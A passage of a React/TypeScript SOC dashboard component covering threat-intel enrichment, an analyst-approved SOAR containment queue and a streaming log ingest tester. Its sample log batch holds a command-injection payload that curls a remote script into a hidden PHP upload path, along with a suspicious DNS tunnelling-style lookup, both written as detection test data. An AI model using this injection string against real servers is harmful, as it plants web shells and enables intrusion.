import React, { useCallback, useEffect, useMemo, useState } from 'react';
import { AnimatePresence, motion } from 'motion/react';
import {
  CheckCircle2,
  Database,
  ExternalLink,
  Loader2,
  Play,
  Radio,
  RefreshCw,
  RotateCcw,
  Search,
  ShieldAlert,
  ShieldCheck,
  Trash2,
  Webhook,
  XCircle,
} from 'lucide-react';
import {
  EnrichmentResponse,
  LogEvent,
  ScreenId,
  SoarActionItem,
  SoarQueueResponse,
  StreamingStatusResponse,
} from '../types/soc';

interface AutomationOpsViewProps {
  events: LogEvent[];
  onInspectEvent: (eventId: string) => void;
  onIngestStreamLines: (rawLines: string) => number;
  onNavigate: (screen: ScreenId) => void;
  onNotify: (msg: string) => void;
}

type OpsTab = 'enrichment' | 'soar' | 'streaming';

function isSafeHttpsUrl(url?: string): boolean {
  if (!url) return false;
  try {
    return new URL(url).protocol === 'https:';
  } catch {
    return false;
  }
}

const SAMPLE_VECTOR_BATCH = [
  {
    collector: 'vector-sidecar',
    host: 'web-prod-02.corp.local',
    source: 'nginx_access.log',
    raw: '91.214.124.18 - - [26/Dec/2026:15:30:11 +0000] "GET /api/v1/export?report_id=204%3Bcurl+-s+http://45.142.212.61/beacon.sh+-o+/var/www/html/uploads/.cache_sync.php HTTP/1.1" 200 41 "-" "Mozilla/5.0"',
  },
  {
    collector: 'vector-sidecar',
    host: 'web-prod-02.corp.local',
    source: 'zeek_dns.log',
    raw: '1766763014.412 Cv9pK11m 10.24.12.18 52310 10.24.1.53 53 udp 0.039 b4e8a9c1f027d364e812a5f9c0.cdn-telemetry-update.net TXT NOERROR',
  },
];

export const AutomationOpsView: React.FC<AutomationOpsViewProps> = ({
  events,
  onInspectEvent,
  onIngestStreamLines,
  onNavigate,
  onNotify,
}) => {
  const [activeTab, setActiveTab] = useState<OpsTab>('enrichment');

  // --- Tab 1: Threat Intelligence Enrichment State ---
  const [customIocInput, setCustomIocInput] = useState('');
  const [enrichment, setEnrichment] = useState<EnrichmentResponse | null>(null);
  const [enrichLoading, setEnrichLoading] = useState(false);
  const [enrichError, setEnrichError] = useState<string | null>(null);

  // --- Tab 2: SOAR Approval Queue State ---
  const [soarQueue, setSoarQueue] = useState<SoarQueueResponse | null>(null);
  const [soarLoading, setSoarLoading] = useState(false);
  const [soarBusyId, setSoarBusyId] = useState<string | null>(null);
  const [approverName, setApproverName] = useState('SOC Tier-2 Lead');
  const [approvalNotes, setApprovalNotes] = useState<Record<string, string>>({});
  const [expandedPayloadId, setExpandedPayloadId] = useState<string | null>(null);

  // --- Tab 3: Streaming Collector State ---
  const [streamingStatus, setStreamingStatus] = useState<StreamingStatusResponse | null>(null);
  const [streamLoading, setStreamLoading] = useState(false);
  const [pushingBatch, setPushingBatch] = useState(false);

  const observedPublicIocs = useMemo(() => {
    const found = new Set<string>();
    const ipv4Re = /^(?:\d{1,3}\.){3}\d{1,3}$/;
    const domainRe = /^(?:[a-z0-9-]+\.)+[a-z]{2,24}$/i;
    for (const ev of events) {
      for (const ioc of ev.iocs ?? []) {
        const clean = ioc.trim().toLowerCase();
        if (ipv4Re.test(clean) && !clean.startsWith('10.') && !clean.startsWith('127.') && !clean.startsWith('192.168.')) {
          found.add(clean);
        } else if (domainRe.test(clean) && !clean.endsWith('.local') && !clean.includes('/')) {
          found.add(clean);
        }
      }
    }
    if (found.size === 0) {
      found.add('185.220.101.42');
      found.add('91.214.124.18');
      found.add('45.142.212.61');
      found.add('cdn-telemetry-update.net');
    }
    return Array.from(found).slice(0, 8);
  }, [events]);

  const runEnrichment = useCallback(
    async (indicators: string[], forceRefresh = false) => {
      if (indicators.length === 0) return;
      setEnrichLoading(true);
      setEnrichError(null);
      try {
        const res = await fetch('/api/enrichment/score', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ indicators, refresh: forceRefresh }),
        });
        const data = (await res.json().catch(() => null)) as
          | (EnrichmentResponse & { error?: string })
          | null;
        if (!res.ok || !data || data.error) {
          throw new Error(data?.error || `Enrichment failed (HTTP ${res.status})`);
        }
        setEnrichment(data);
      } catch (err) {
        setEnrichError(err instanceof Error ? err.message : 'Unable to score indicators.');
      } finally {
        setEnrichLoading(false);
      }
    },
    []
  );

  const loadSoarQueue = useCallback(async () => {
    setSoarLoading(true);
    try {
      const res = await fetch('/api/soar/queue');
      if (res.ok) {
        const data = (await res.json()) as SoarQueueResponse;
        setSoarQueue(data);
      }
    } finally {
      setSoarLoading(false);
    }
  }, []);

  const loadStreamingStatus = useCallback(async () => {
    setStreamLoading(true);
    try {
      const res = await fetch('/api/streaming/status');
      if (res.ok) {
        const data = (await res.json()) as StreamingStatusResponse;
        setStreamingStatus(data);
      }
    } finally {
      setStreamLoading(false);
    }
  }, []);

  useEffect(() => {
    void runEnrichment(observedPublicIocs, false);
    void loadSoarQueue();
    void loadStreamingStatus();
  }, [loadSoarQueue, loadStreamingStatus, observedPublicIocs, runEnrichment]);

  const handleEnrichCustom = (e: React.FormEvent) => {
    e.preventDefault();
    const trimmed = customIocInput.trim();
    if (!trimmed) return;
    const merged = Array.from(new Set([trimmed, ...observedPublicIocs]));
    setCustomIocInput('');
    void runEnrichment(merged, false);
  };

  const handleFlushCache = async () => {
    await fetch('/api/enrichment/cache', { method: 'DELETE' });
    onNotify('Cleared local IOC enrichment TTL cache.');
    void runEnrichment(observedPublicIocs, true);
  };

  const handleSoarDecision = async (action: SoarActionItem, decision: 'approve' | 'reject') => {
    setSoarBusyId(action.actionId);
    try {
      const res = await fetch(`/api/soar/actions/${encodeURIComponent(action.actionId)}/${decision}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          approver: approverName,
          note: approvalNotes[action.actionId] || undefined,
        }),
      });
      const payload = (await res.json().catch(() => null)) as {
        action?: SoarActionItem;
        error?: string;
      } | null;
      if (!res.ok || !payload?.action) {
        onNotify(payload?.error || `Failed to ${decision} ${action.actionId}.`);
        return;
      }
      setSoarQueue((prev) =>
        prev
          ? {
              ...prev,
              actions: prev.actions.map((a) =>
                a.actionId === payload.action!.actionId ? payload.action! : a
              ),
            }
          : prev
      );
      onNotify(
        decision === 'approve'
          ? `${action.actionId} approved & dispatched (${payload.action.status.replace(/_/g, ' ')}).`
          : `${action.actionId} rejected at approval gate.`
      );
    } finally {
      setSoarBusyId(null);
    }
  };

  const handleResetSoar = async () => {
    const res = await fetch('/api/soar/reset', { method: 'POST' });
    if (res.ok) {
      const data = (await res.json()) as SoarQueueResponse;
      setSoarQueue(data);
      onNotify('Reset SOAR approval queue to pending containment items.');
    }
  };

  const handlePushSampleVectorBatch = async () => {
    setPushingBatch(true);
    try {
      const res = await fetch('/api/streaming/ingest', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ events: SAMPLE_VECTOR_BATCH }),
      });
      const payload = (await res.json().catch(() => null)) as {
        accepted?: number;
        error?: string;
      } | null;
      if (!res.ok) {
        onNotify(payload?.error || 'Streaming ingest request rejected.');
        return;
      }
      const rawText = SAMPLE_VECTOR_BATCH.map((e) => e.raw).join('\n');
      const addedCount = onIngestStreamLines(rawText);
      await loadStreamingStatus();
      onNotify(`Ingested ${payload?.accepted ?? addedCount} Vector stream events into live SOC corpus.`);
    } finally {
      setPushingBatch(false);
    }
  };

  const pendingSoarCount =
    soarQueue?.actions.filter((a) => a.status === 'pending_approval').length ?? 0;

  return (
    <div className="space-y-6">
      {/* Page Header & Segmented Switch */}
      <div className="flex flex-col lg:flex-row lg:items-end justify-between gap-4 pb-5 border-b border-slate-200 dark:border-slate-800/80">
        <div className="space-y-1.5">
          <div className="text-xs font-mono text-slate-500 dark:text-slate-400 tabular-nums">
            SOC Integrations · Async Threat Enrichment · SOAR Approval Gates · 24/7 Streaming Pipeline
          </div>
          <h1 className="font-display text-2xl font-bold tracking-tight text-slate-900 dark:text-white">
            Automation, Enrichment & Streaming Ops
          </h1>
        </div>

        <div
          className="inline-flex items-center p-1 rounded-xl bg-slate-200/75 dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 self-start lg:self-auto"
          role="tablist"
          aria-label="SOC Operations Modules"
        >
          <button
            type="button"
            role="tab"
            aria-selected={activeTab === 'enrichment'}
            onClick={() => setActiveTab('enrichment')}
            className={`px-3.5 py-1.5 text-xs font-medium rounded-lg transition-all whitespace-nowrap ${
              activeTab === 'enrichment'
                ? 'bg-white dark:bg-white/[0.11] text-slate-900 dark:text-white shadow-xs'
                : 'text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-slate-200'
            }`}
          >
            IOC Enrichment
          </button>
          <button
            type="button"
            role="tab"
            aria-selected={activeTab === 'soar'}
            onClick={() => setActiveTab('soar')}
            className={`px-3.5 py-1.5 text-xs font-medium rounded-lg transition-all whitespace-nowrap ${
              activeTab === 'soar'
                ? 'bg-white dark:bg-white/[0.11] text-slate-900 dark:text-white shadow-xs'
                : 'text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-slate-200'
            }`}
          >
            SOAR Webhooks{pendingSoarCount > 0 ? ` (${pendingSoarCount})` : ''}
          </button>
          <button
            type="button"
            role="tab"
            aria-selected={activeTab === 'streaming'}
            onClick={() => setActiveTab('streaming')}
            className={`px-3.5 py-1.5 text-xs font-medium rounded-lg transition-all whitespace-nowrap ${
              activeTab === 'streaming'
                ? 'bg-white dark:bg-white/[0.11] text-slate-900 dark:text-white shadow-xs'
                : 'text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-slate-200'
            }`}
          >
            Streaming Collector
          </button>
        </div>
      </div>

      <AnimatePresence mode="wait">
        {/* ================= TAB 1: ASYNC IOC ENRICHMENT ================= */}
        {activeTab === 'enrichment' && (
          <motion.div
            key="enrichment"
            initial={{ opacity: 0, y: 8 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: -6 }}
            transition={{ duration: 0.18, ease: [0.16, 1, 0.3, 1] }}
            className="space-y-6"
          >
            {/* Controls & Cache Bar */}
            <div className="p-5 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 flex flex-col xl:flex-row xl:items-center justify-between gap-4">
              <form onSubmit={handleEnrichCustom} className="flex flex-1 items-center gap-2.5 max-w-xl">
                <div className="relative flex-1">
                  <Search className="w-4 h-4 text-slate-400 absolute left-3.5 top-1/2 -translate-y-1/2 pointer-events-none" />
                  <input
                    type="text"
                    value={customIocInput}
                    onChange={(e) => setCustomIocInput(e.target.value)}
                    placeholder="Score public IPv4 or external domain (e.g., 185.220.101.42)..."
                    className="w-full pl-10 pr-4 py-2 text-xs font-mono rounded-xl bg-slate-50 dark:bg-[#0A0F1A] border border-slate-200 dark:border-slate-800 text-slate-900 dark:text-slate-100 placeholder:text-slate-400 focus:outline-none focus:ring-2 focus:ring-blue-500"
                  />
                </div>
                <button
                  type="submit"
                  disabled={enrichLoading || !customIocInput.trim()}
                  className="glass-btn-primary px-4 py-2 text-xs disabled:opacity-45"
                >
                  <span>Enrich IOC</span>
                </button>
              </form>

              <div className="flex flex-wrap items-center gap-2.5 text-xs">
                <span className="font-mono text-slate-500 dark:text-slate-400 tabular-nums">
                  Local Cache: {enrichment?.cacheSize ?? 0} entries · TTL {Math.round((enrichment?.cacheTtlSeconds ?? 3600) / 60)}m
                </span>
                <button
                  type="button"
                  onClick={() => void runEnrichment(observedPublicIocs, true)}
                  disabled={enrichLoading}
                  className="glass-btn px-3 py-1.5 text-xs"
                >
                  <RefreshCw className={`w-3.5 h-3.5 ${enrichLoading ? 'animate-spin' : ''}`} />
                  <span>Force Re-Score</span>
                </button>
                <button
                  type="button"
                  onClick={() => void handleFlushCache()}
                  className="glass-btn px-3 py-1.5 text-xs"
                >
                  <Trash2 className="w-3.5 h-3.5" />
                  <span>Flush Cache</span>
                </button>
              </div>
            </div>

            {/* Provider Readiness Summary */}
            {enrichment && (
              <div className="grid grid-cols-1 sm:grid-cols-2 xl:grid-cols-4 gap-4">
                {(['GreyNoise', 'VirusTotal', 'AbuseIPDB', 'MISP'] as const).map((provider) => {
                  const active = enrichment.providerStatus[provider];
                  return (
                    <div
                      key={provider}
                      className="p-4 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 space-y-1"
                    >
                      <div className="flex items-center justify-between text-xs">
                        <span className="font-display font-semibold text-slate-900 dark:text-white">
                          {provider}
                        </span>
                        <span
                          className={`font-mono font-medium ${
                            active
                              ? 'text-emerald-600 dark:text-emerald-400'
                              : 'text-slate-500 dark:text-slate-400'
                          }`}
                        >
                          {active ? 'Live API Active' : 'Env Key Optional'}
                        </span>
                      </div>
                      <p className="text-[11px] text-slate-500 dark:text-slate-400">
                        {provider === 'GreyNoise'
                          ? 'Live Community API queried asynchronously on server'
                          : active
                          ? 'Configured via server environment secret'
                          : `Set ${provider === 'MISP' ? 'MISP_BASE_URL & MISP_API_KEY' : `${provider.toUpperCase()}_API_KEY`} on server`}
                      </p>
                    </div>
                  );
                })}
              </div>
            )}

            {enrichError && (
              <div className="p-4 rounded-xl bg-white dark:bg-[#111726] border border-red-500/30 text-xs text-red-600 dark:text-red-400">
                {enrichError}
              </div>
            )}

            {/* Scored Indicators Table */}
            <div className="rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 divide-y divide-slate-200 dark:divide-slate-800/80">
              {enrichLoading && !enrichment ? (
                <div className="p-10 flex items-center justify-center gap-2.5 text-xs text-slate-500 dark:text-slate-400">
                  <Loader2 className="w-4 h-4 animate-spin" />
                  <span>Running asynchronous threat intelligence scoring...</span>
                </div>
              ) : (
                (enrichment?.results ?? []).map((item) => {
                  const verdictColor =
                    item.verdict === 'malicious'
                      ? 'text-red-600 dark:text-red-400'
                      : item.verdict === 'suspicious'
                      ? 'text-amber-600 dark:text-amber-400'
                      : item.verdict === 'low_risk'
                      ? 'text-emerald-600 dark:text-emerald-400'
                      : 'text-slate-500 dark:text-slate-400';

                  return (
                    <div key={item.indicator} className="p-5 space-y-4">
                      <div className="flex flex-wrap items-baseline justify-between gap-4">
                        <div className="space-y-0.5">
                          <div className="flex items-center gap-2.5 font-mono text-sm font-semibold text-slate-900 dark:text-white">
                            <span>{item.indicator}</span>
                            <span className="text-xs font-normal text-slate-400">·</span>
                            <span className={`text-xs uppercase ${verdictColor}`}>
                              {item.verdict.replace('_', ' ')}
                            </span>
                          </div>
                          <div className="text-xs font-mono text-slate-500 dark:text-slate-400 tabular-nums">
                            Type: {item.iocType.toUpperCase()} · {item.cached ? 'Served from Local TTL Cache' : 'Fresh Async Lookup'} · {item.enrichedAtUtc.slice(11, 19)} UTC
                          </div>
                        </div>

                        <div className="text-right font-mono tabular-nums">
                          <div className="text-[11px] text-slate-500 dark:text-slate-400">
                            Composite Risk Score
                          </div>
                          <div className={`text-xl font-semibold ${verdictColor}`}>
                            {item.riskScore}/100
                          </div>
                        </div>
                      </div>

                      <div className="grid grid-cols-1 md:grid-cols-2 xl:grid-cols-4 gap-3 pt-2 border-t border-slate-100 dark:border-slate-800/70">
                        {item.providers.map((prov) => (
                          <div key={prov.provider} className="space-y-1 text-xs">
                            <div className="flex items-center justify-between gap-2">
                              <span className="font-semibold text-slate-800 dark:text-slate-200">
                                {prov.provider}
                              </span>
                              <div className="flex items-center gap-2 font-mono tabular-nums">
                                <span
                                  className={
                                    prov.status === 'ok'
                                      ? 'text-blue-600 dark:text-blue-400 font-semibold'
                                      : 'text-slate-400 dark:text-slate-500'
                                  }
                                >
                                  {prov.score !== null ? `${prov.score}/100` : prov.status.replace('_', ' ')}
                                </span>
                                {isSafeHttpsUrl(prov.link) && (
                                  <a
                                    href={prov.link}
                                    target="_blank"
                                    rel="noopener noreferrer"
                                    aria-label={`Open ${prov.provider} report for ${item.indicator}`}
                                    className="text-slate-400 hover:text-blue-500"
                                  >
                                    <ExternalLink className="w-3 h-3" />
                                  </a>
                                )}
                              </div>
                            </div>
                            <p className="text-[11px] text-slate-500 dark:text-slate-400 leading-relaxed">
                              {prov.summary}
                            </p>
                          </div>
                        ))}
                      </div>
                    </div>
                  );
                })
              )}
            </div>
          </motion.div>
        )}

        {/* ================= TAB 2: SOAR CONTAINMENT GATES ================= */}
        {activeTab === 'soar' && (
          <motion.div
            key="soar"
            initial={{ opacity: 0, y: 8 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: -6 }}
            transition={{ duration: 0.18, ease: [0.16, 1, 0.3, 1] }}
            className="space-y-6"
          >
            {/* Approval Gate Governance Bar */}
            <div className="p-5 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 flex flex-col lg:flex-row lg:items-center justify-between gap-4">
              <div className="space-y-1">
                <div className="flex items-center gap-2 text-sm font-display font-semibold text-slate-900 dark:text-white">
                  <Webhook className="w-4 h-4 text-blue-500" />
                  <span>Human-in-the-Loop Containment Gate — Rules DRL-003 · DRL-007 · DRL-008</span>
                </div>
                <p className="text-xs text-slate-500 dark:text-slate-400">
                  High-confidence detections queue signed HMAC-SHA256 webhooks for EDR isolation, firewall blocking, and PagerDuty/Jira escalation. Explicit analyst approval is mandatory before dispatch.
                </p>
              </div>

              <div className="flex flex-wrap items-center gap-2.5 shrink-0">
                <input
                  type="text"
                  value={approverName}
                  onChange={(e) => setApproverName(e.target.value)}
                  aria-label="Approving analyst identity"
                  placeholder="Approver Name"
                  className="px-3 py-1.5 text-xs rounded-lg bg-slate-50 dark:bg-[#0A0F1A] border border-slate-200 dark:border-slate-800 text-slate-900 dark:text-slate-100 w-40 focus:outline-none focus:ring-2 focus:ring-blue-500"
                />
                <button
                  type="button"
                  onClick={() => void handleResetSoar()}
                  className="glass-btn px-3 py-1.5 text-xs"
                >
                  <RotateCcw className="w-3.5 h-3.5" />
                  <span>Reset Queue</span>
                </button>
              </div>
            </div>

            {/* Approval Queue Cards */}
            <div className="space-y-4">
              {soarLoading && !soarQueue ? (
                <div className="p-10 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 text-center text-xs text-slate-500">
                  Loading SOAR containment queue...
                </div>
              ) : (
                (soarQueue?.actions ?? []).map((action) => {
                  const isPending = action.status === 'pending_approval';
                  const isBusy = soarBusyId === action.actionId;
                  const payloadOpen = expandedPayloadId === action.actionId;

                  return (
                    <div
                      key={action.actionId}
                      className="p-6 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 space-y-4"
                    >
                      <div className="flex flex-col lg:flex-row lg:items-start justify-between gap-4">
                        <div className="space-y-1.5">
                          <div className="flex flex-wrap items-center gap-2 font-mono text-xs tabular-nums">
                            <span className="font-semibold text-slate-900 dark:text-white">
                              {action.actionId}
                            </span>
                            <span className="text-slate-400">·</span>
                            <span className="font-semibold text-red-600 dark:text-red-400">
                              {action.ruleId}
                            </span>
                            <span className="text-slate-400">·</span>
                            <span className="text-slate-600 dark:text-slate-300">
                              {action.targetSystem}
                            </span>
                            <span className="text-slate-400">·</span>
                            <button
                              type="button"
                              onClick={() => onInspectEvent(action.evidenceId)}
                              className="text-blue-600 dark:text-blue-400 hover:underline"
                            >
                              Evidence {action.evidenceId}
                            </button>
                          </div>

                          <h3 className="font-display text-base font-semibold text-slate-900 dark:text-white">
                            {action.title}
                          </h3>
                          <p className="text-xs text-slate-600 dark:text-slate-400 leading-relaxed max-w-3xl">
                            {action.rationale}
                          </p>
                          <div className="text-xs font-mono text-slate-500 dark:text-slate-400">
                            Target: <span className="text-slate-800 dark:text-slate-200">{action.target}</span>
                            {' · '}
                            Webhook Env: {action.webhookEnvVar} ({action.webhookConfigured ? 'Live HTTPS' : 'Audit Dry-Run'})
                          </div>
                        </div>

                        {/* Status / Gate Action Buttons */}
                        <div className="flex flex-col sm:items-end gap-2 shrink-0">
                          <div
                            className={`flex items-center gap-1.5 font-mono text-xs font-semibold ${
                              action.status === 'pending_approval'
                                ? 'text-amber-600 dark:text-amber-400'
                                : action.status === 'rejected'
                                ? 'text-slate-500 dark:text-slate-400'
                                : 'text-emerald-600 dark:text-emerald-400'
                            }`}
                          >
                            {action.status === 'pending_approval' ? (
                              <ShieldAlert className="w-3.5 h-3.5" />
                            ) : action.status === 'rejected' ? (
                              <XCircle className="w-3.5 h-3.5" />
                            ) : (
                              <CheckCircle2 className="w-3.5 h-3.5" />
                            )}
                            <span>
                              {action.status === 'pending_approval'
                                ? 'Awaiting Analyst Approval'
                                : action.status === 'dispatched_live'
                                ? `Dispatched Live (HTTP ${action.httpStatus ?? 200})`
                                : action.status === 'dispatched_dry_run'
                                ? 'Approved · Signed Dry-Run'
                                : 'Rejected by Analyst'}
                            </span>
                          </div>

                          <button
                            type="button"
                            onClick={() =>
                              setExpandedPayloadId(payloadOpen ? null : action.actionId)
                            }
                            className="text-xs text-blue-600 dark:text-blue-400 hover:underline"
                          >
                            {payloadOpen ? 'Hide Signed Payload' : 'Inspect Webhook Payload'}
                          </button>
                        </div>
                      </div>

                      {payloadOpen && (
                        <pre className="p-4 rounded-lg bg-slate-950 text-slate-200 font-mono text-[11px] leading-relaxed overflow-x-auto border border-slate-800">
                          {JSON.stringify(action.payloadPreview, null, 2)}
                        </pre>
                      )}

                      {isPending ? (
                        <div className="pt-3 border-t border-slate-100 dark:border-slate-800/80 flex flex-col sm:flex-row sm:items-center justify-between gap-3">
                          <input
                            type="text"
                            value={approvalNotes[action.actionId] ?? ''}
                            onChange={(e) =>
                              setApprovalNotes((prev) => ({
                                ...prev,
                                [action.actionId]: e.target.value,
                              }))
                            }
                            placeholder="Optional analyst approval / rejection rationale for SOC 2 audit log..."
                            className="flex-1 px-3 py-2 text-xs rounded-lg bg-slate-50 dark:bg-[#0A0F1A] border border-slate-200 dark:border-slate-800 text-slate-900 dark:text-slate-100 focus:outline-none focus:ring-2 focus:ring-blue-500"
                          />

                          <div className="flex items-center gap-2 shrink-0">
                            <button
                              type="button"
                              disabled={isBusy}
                              onClick={() => void handleSoarDecision(action, 'reject')}
                              className="glass-btn px-3.5 py-2 text-xs text-slate-600 dark:text-slate-300"
                            >
                              <span>Reject</span>
                            </button>
                            <button
                              type="button"
                              disabled={isBusy}
                              onClick={() => void handleSoarDecision(action, 'approve')}
                              className="glass-btn-primary px-4 py-2 text-xs"
                            >
                              <ShieldCheck className="w-3.5 h-3.5" />
                              <span>{isBusy ? 'Dispatching...' : 'Approve & Dispatch'}</span>
                            </button>
                          </div>
                        </div>
                      ) : (
                        <div className="pt-3 border-t border-slate-100 dark:border-slate-800/80 flex flex-wrap items-center justify-between gap-2 text-xs font-mono text-slate-500 dark:text-slate-400">
                          <span>
                            Decided by {action.decidedBy} at {action.decidedAtUtc?.slice(11, 19)} UTC — {action.decisionNote}
                          </span>
                          {action.hmacSignature && (
                            <span className="truncate max-w-xs" title={action.hmacSignature}>
                              HMAC: {action.hmacSignature.slice(0, 26)}...
                            </span>
                          )}
                        </div>
                      )}
                    </div>
                  );
                })
              )}
            </div>
          </motion.div>
        )}

        {/* ================= TAB 3: STREAMING COLLECTOR (KAFKA / VECTOR / OPENSEARCH / CLICKHOUSE) ================= */}
        {activeTab === 'streaming' && (
          <motion.div
            key="streaming"
            initial={{ opacity: 0, y: 8 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: -6 }}
            transition={{ duration: 0.18, ease: [0.16, 1, 0.3, 1] }}
            className="space-y-6"
          >
            {/* Architecture & Health Strip */}
            <div className="grid grid-cols-1 sm:grid-cols-2 xl:grid-cols-4 gap-4">
              <div className="p-5 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 space-y-1.5">
                <div className="flex items-center justify-between text-xs text-slate-500 dark:text-slate-400">
                  <span>Vector Sidecar Collector</span>
                  <Radio className="w-3.5 h-3.5 text-blue-500" />
                </div>
                <div className="font-mono text-sm font-semibold text-slate-900 dark:text-white">
                  {streamingStatus?.vector.collectorConfigPath ?? 'deploy/vector/vector.toml'}
                </div>
                <div className="text-xs text-slate-500 dark:text-slate-400">
                  HTTP Push: {streamingStatus?.ingestEndpoint ?? '/api/streaming/ingest'}
                </div>
              </div>

              <div className="p-5 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 space-y-1.5">
                <div className="flex items-center justify-between text-xs text-slate-500 dark:text-slate-400">
                  <span>Apache Kafka Message Bus</span>
                  <Radio className="w-3.5 h-3.5 text-sky-500" />
                </div>
                <div className="font-mono text-sm font-semibold text-slate-900 dark:text-white truncate">
                  {streamingStatus?.kafka.topic ?? 'drumline.telemetry.raw'}
                </div>
                <div className="text-xs font-mono text-slate-500 dark:text-slate-400">
                  Broker: {streamingStatus?.kafka.bootstrapServers ?? 'kafka:9092'}
                </div>
              </div>

              <div className="p-5 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 space-y-1.5">
                <div className="flex items-center justify-between text-xs text-slate-500 dark:text-slate-400">
                  <span>OpenSearch Index Sink</span>
                  <Database className="w-3.5 h-3.5 text-emerald-500" />
                </div>
                <div className="font-mono text-sm font-semibold text-slate-900 dark:text-white truncate">
                  {streamingStatus?.backends.opensearch.indexPrefix ?? 'drumline-events'}-*
                </div>
                <div className="text-xs font-mono text-slate-500 dark:text-slate-400 truncate">
                  {streamingStatus?.backends.opensearch.url ?? 'http://opensearch:9200'}
                </div>
              </div>

              <div className="p-5 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 space-y-1.5">
                <div className="flex items-center justify-between text-xs text-slate-500 dark:text-slate-400">
                  <span>ClickHouse Analytics DB</span>
                  <Database className="w-3.5 h-3.5 text-amber-500" />
                </div>
                <div className="font-mono text-sm font-semibold text-slate-900 dark:text-white">
                  {streamingStatus?.backends.clickhouse.database ?? 'drumline'}.security_events
                </div>
                <div className="text-xs font-mono text-slate-500 dark:text-slate-400 truncate">
                  {streamingStatus?.backends.clickhouse.url ?? 'http://clickhouse:8123'}
                </div>
              </div>
            </div>

            {/* Live HTTP Collector Ingest Tester */}
            <div className="p-6 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 space-y-4">
              <div className="flex flex-col md:flex-row md:items-center justify-between gap-4">
                <div className="space-y-1">
                  <h2 className="font-display text-base font-semibold text-slate-900 dark:text-white">
                    Live Vector / Kafka HTTP Ingestion Endpoint
                  </h2>
                  <p className="text-xs text-slate-500 dark:text-slate-400">
                    Test the live <span className="font-mono">POST /api/streaming/ingest</span> webhook used by the Vector sidecar. Accepted records are immediately scored by all built-in, Sigma, and YARA rules.
                  </p>
                </div>

                <div className="flex flex-wrap items-center gap-2.5 shrink-0">
                  <button
                    type="button"
                    onClick={() => onNavigate('repository')}
                    className="glass-btn px-3.5 py-2 text-xs"
                  >
                    <span>View Sidecar Configs</span>
                  </button>
                  <button
                    type="button"
                    disabled={pushingBatch}
                    onClick={() => void handlePushSampleVectorBatch()}
                    className="glass-btn-primary px-4 py-2 text-xs"
                  >
                    <Play className="w-3.5 h-3.5" />
                    <span>{pushingBatch ? 'Streaming Batch...' : 'Push Test Vector Batch'}</span>
                  </button>
                </div>
              </div>

              <div className="grid grid-cols-1 sm:grid-cols-3 gap-4 pt-3 border-t border-slate-100 dark:border-slate-800/80 text-xs font-mono tabular-nums">
                <div>
                  <span className="text-slate-500 dark:text-slate-400">Total Streamed Events: </span>
                  <span className="font-semibold text-slate-900 dark:text-white">
                    {streamingStatus?.metrics.totalStreamedEvents ?? 0}
                  </span>
                </div>
                <div>
                  <span className="text-slate-500 dark:text-slate-400">Vector Batches Received: </span>
                  <span className="font-semibold text-slate-900 dark:text-white">
                    {streamingStatus?.metrics.batchesReceived ?? 0}
                  </span>
                </div>
                <div>
                  <span className="text-slate-500 dark:text-slate-400">Last Ingest: </span>
                  <span className="font-semibold text-slate-900 dark:text-white">
                    {streamingStatus?.metrics.lastIngestUtc
                      ? `${streamingStatus.metrics.lastIngestUtc.slice(11, 19)} UTC`
                      : 'Awaiting stream'}
                  </span>
                </div>
              </div>

              <div className="space-y-1.5">
                <div className="text-xs font-medium text-slate-500 dark:text-slate-400">
                  Sidecar Deployment Command (Kafka + Vector + OpenSearch + ClickHouse)
                </div>
                <pre className="p-3.5 rounded-lg bg-slate-950 text-slate-200 font-mono text-xs overflow-x-auto border border-slate-800">
{`docker compose -f deploy/docker-compose.streaming.yml up -d
python3 scripts/stream_consumer.py --mode kafka --bootstrap kafka:9092 --sink all`}
                </pre>
              </div>
            </div>

            {/* Streamed Buffer Table */}
            <div className="rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 overflow-hidden">
              <div className="px-6 py-4 border-b border-slate-200 dark:border-slate-800/80 flex items-center justify-between">
                <h3 className="font-display text-sm font-semibold text-slate-900 dark:text-white">
                  Recent Streamed Telemetry Buffer
                </h3>
                <button
                  type="button"
                  onClick={() => void loadStreamingStatus()}
                  disabled={streamLoading}
                  className="glass-btn px-2.5 py-1 text-xs"
                >
                  <RefreshCw className={`w-3 h-3 ${streamLoading ? 'animate-spin' : ''}`} />
                  <span>Refresh</span>
                </button>
              </div>

              <div className="overflow-x-auto">
                <table className="w-full text-left border-collapse text-xs">
                  <thead>
                    <tr className="border-b border-slate-200 dark:border-slate-800/80 text-slate-500 dark:text-slate-400">
                      <th className="py-3 pl-6 pr-3">Stream ID</th>
                      <th className="py-3 px-3">Ingested (UTC)</th>
                      <th className="py-3 px-3">Collector / Host</th>
                      <th className="py-3 pl-3 pr-6">Raw Payload</th>
                    </tr>
                  </thead>
                  <tbody className="divide-y divide-slate-100 dark:divide-slate-800/70">
                    {(streamingStatus?.recentEvents ?? []).length === 0 ? (
                      <tr>
                        <td colSpan={4} className="py-10 text-center text-slate-500 dark:text-slate-400">
